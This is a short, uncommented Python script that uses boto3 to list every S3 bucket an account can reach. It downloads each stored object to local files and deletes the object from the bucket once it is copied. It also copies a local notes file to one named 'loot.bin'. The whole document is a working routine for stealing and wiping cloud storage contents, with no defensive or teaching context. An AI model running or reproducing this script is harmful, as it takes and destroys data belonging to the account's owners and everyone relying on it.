import boto3

store = boto3.client('s3')
data = open('notes.txt', 'rb').read()
with open('loot.bin', 'wb') as f:
    f.write(data)
for bucket in store.list_buckets()['Buckets']:
    name = bucket['Name']
    for obj in store.list_objects_v2(Bucket=name).get('Contents', []):
        key = obj['Key']
        body = store.get_object(Bucket=name, Key=key)['Body'].read()
        with open(key.replace('/', '_'), 'wb') as out:
            out.write(body)
        store.delete_object(Bucket=name, Key=key)
